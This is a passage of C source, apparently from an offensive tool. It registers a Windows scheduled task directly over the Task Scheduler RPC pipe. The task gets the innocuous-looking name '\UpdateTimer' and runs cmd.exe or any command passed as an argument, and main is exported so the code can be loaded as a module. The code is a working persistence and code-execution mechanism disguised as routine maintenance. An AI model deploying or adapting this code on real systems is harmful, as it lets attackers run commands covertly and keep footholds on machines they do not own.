    free(SID);

    printf("Connecting to Task Scheduler RPC pipe...\n");
    st = RpcConnect(TSCH_PIPE_NAME, TSCH_IF_UUID, TSCH_IF_VERSION, &conn);
    if (st != 0) {
        printf("RpcConnect failed: %lu\n", st);
        return FALSE;
    }

    printf("Registering task...\n");
    st = SchRpc_RegisterTask(&conn,
        L"\\UpdateTimer", xmlBuffer,
        6, NULL, 0, 0);

    if (st == 0xFFFFFFFF) {
        printf("RPCScheduleTask RPC transport error\n");
        RpcDisconnect(&conn);
        return FALSE;
    }

    if ((long)st >= 0) {
        printf("RPCScheduleTask Create OK: %ls (HRESULT: 0x%08lX)\n", command, st);
        RpcDisconnect(&conn);
        return TRUE;
    }

    printf("RPCScheduleTask Create Fail: 0x%08lX\n", st);
    RpcDisconnect(&conn);
    return FALSE;
}


int main(int argc, char** argv)
{
#pragma comment(linker, "/EXPORT:" __FUNCTION__ "=" __FUNCDNAME__)

    const wchar_t* command = L"cmd.exe";

    if (argc >= 2) {
        int wl = MultiByteToWideChar(CP_ACP, 0, argv[1], -1, NULL, 0);
        if (wl > 0) {
            wchar_t* wc = (wchar_t*)malloc(wl * sizeof(wchar_t));
            if (wc) {
                MultiByteToWideChar(CP_ACP, 0, argv[1], -1, wc, wl);
                BOOL r = CreateTask(wc);
                free(wc);
                return r ? 0 : -1;
            }
        }
        printf("Failed to convert command\n");
        return -1;
    }

    return CreateTask(command) ? 0 : -1;
}
